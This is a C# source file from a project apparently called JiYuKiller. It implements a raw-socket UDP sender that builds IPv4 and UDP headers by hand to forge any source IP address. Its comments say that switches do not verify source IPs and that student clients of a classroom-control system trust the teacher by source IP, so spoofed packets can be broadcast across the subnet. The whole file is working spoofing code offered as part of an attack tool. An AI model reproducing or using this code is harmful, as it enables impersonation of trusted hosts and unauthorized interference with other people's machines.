using System.Net;
using System.Net.Sockets;
using System.Runtime.InteropServices;

namespace JiYuKiller.Core.Net;

/// <summary>
/// 原始套接字 UDP 发包（IP_HDRINCL）——自构造 IPv4+UDP 头，伪造任意源 IP。
/// 二层交换环境不校验源 IP，学生端按包内字段/源 IP 信任教师，故可整网段广播伪造包。
/// 需要管理员权限 + Windows 防火墙放行（本程序建议整体以管理员运行）。
/// </summary>
public static class UdpRaw
{
    private const int AfInet = 2, SockRaw = 3, IpprotoRaw = 255, IpprotoUdp = 17;
    private const int SolSocket = 0xFFFF, IpProtoIp = 0, IpHdrincl = 2, SoBroadcast = 0x20;

    [DllImport("ws2_32.dll", SetLastError = true)]
    private static extern IntPtr socket(int af, int type, int protocol);
    [DllImport("ws2_32.dll", SetLastError = true)]
    private static extern int setsockopt(IntPtr s, int level, int optname, ref int optval, int optlen);
    [DllImport("ws2_32.dll", SetLastError = true)]
    private static extern int sendto(IntPtr s, byte[] buf, int len, int flags, ref sockaddr_in to, int tolen);
    [DllImport("ws2_32.dll", SetLastError = true)]
    private static extern int closesocket(IntPtr s);
    [DllImport("ws2_32.dll")]
    private static extern int WSAGetLastError();

    [StructLayout(LayoutKind.Sequential)]
    private struct sockaddr_in
    {
        public short sin_family;
        public ushort sin_port;
        public uint sin_addr;
        public long sin_zero;
    }

    public const int SockErr = -1;

    private static uint IpToU32(string ip)
    {
        var parts = ip.Split('.');
        return (uint)(byte.Parse(parts[0]) | byte.Parse(parts[1]) << 8 | byte.Parse(parts[2]) << 16 | byte.Parse(parts[3]) << 24);
    }

    /// <summary>发送伪造源 IP 的 UDP 包。返回 0 成功 / 1 无权限 / 2 发送失败 / 3 参数错误。</summary>
    public static int SendSpoofed(byte[] payload, string srcIp, string dstIp, int srcPort, int dstPort)
    {
        if (payload.Length + 28 > 65535) return 3;

        uint src = IpToU32(srcIp), dst = IpToU32(dstIp);
        int total = 20 + 8 + payload.Length;
        var pkt = new byte[total];

        // ---- IPv4 头 ----
        pkt[0] = 0x45;                    // IPv4 + IHL5
        pkt[2] = (byte)(total >> 8);
        pkt[3] = (byte)total;
        // id = 0, flags/frag = 0
        pkt[8] = 128;                     // TTL
        pkt[9] = 17;                      // UDP
        BitConverter.GetBytes(src).CopyTo(pkt, 12);
        BitConverter.GetBytes(dst).CopyTo(pkt, 16);
        ushort ipSum = Checksum(pkt, 0, 20);
        pkt[10] = (byte)(ipSum >> 8); pkt[11] = (byte)ipSum;

        // ---- UDP 头 ----
        pkt[20] = (byte)(srcPort >> 8); pkt[21] = (byte)srcPort;
        pkt[22] = (byte)(dstPort >> 8); pkt[23] = (byte)dstPort;
        int udpLen = 8 + payload.Length;
        pkt[24] = (byte)(udpLen >> 8); pkt[25] = (byte)udpLen;
        payload.CopyTo(pkt, 28);
        // UDP checksum（IPv4 下可为 0=不校验，多数栈接受；此处计算完整值更稳）
        var pseudo = new byte[12 + udpLen];
        BitConverter.GetBytes(src).CopyTo(pseudo, 0);
        BitConverter.GetBytes(dst).CopyTo(pseudo, 4);
        pseudo[8] = 0; pseudo[9] = 17;
        pseudo[10] = (byte)(udpLen >> 8); pseudo[11] = (byte)udpLen;
        Array.Copy(pkt, 20, pseudo, 12, udpLen);
        ushort udpSum = Checksum(pseudo, 0, pseudo.Length);
        if (udpSum != 0) { pkt[26] = (byte)(udpSum >> 8); pkt[27] = (byte)udpSum; }

        IntPtr s = socket(AfInet, SockRaw, IpprotoRaw);
        if (s == (IntPtr)(-1))
        {
            int err = WSAGetLastError();
            return err is 10013 or 10091 or 10045 ? 1 : 2;   // WSAEACCES/WSANOINIT/WSAEOPNOTSUPP
        }
        try
        {
            int one = 1;
            setsockopt(s, IpProtoIp, IpHdrincl, ref one, 4);
            setsockopt(s, SolSocket, SoBroadcast, ref one, 4);

            var to = new sockaddr_in { sin_family = AfInet, sin_port = (ushort)((dstPort >> 8) | (dstPort << 8)), sin_addr = dst };
            int sent = sendto(s, pkt, pkt.Length, 0, ref to, Marshal.SizeOf<sockaddr_in>());
            return sent == pkt.Length ? 0 : 2;
        }
        finally { closesocket(s); }
    }

    /// <summary>标准 RFC1071 校验和（IPv4 头校验无需伪头）。</summary>
    public static ushort Checksum(byte[] data, int offset, int count)
    {
        uint sum = 0;
        int i = offset, end = offset + count;
        for (; i + 1 < end; i += 2)
            sum += (uint)((data[i] << 8) | data[i + 1]);
        if (i < end) sum += (uint)(data[i] << 8);
        while ((sum >> 16) != 0) sum = (sum & 0xFFFF) + (sum >> 16);
        return (ushort)~sum;
    }
}
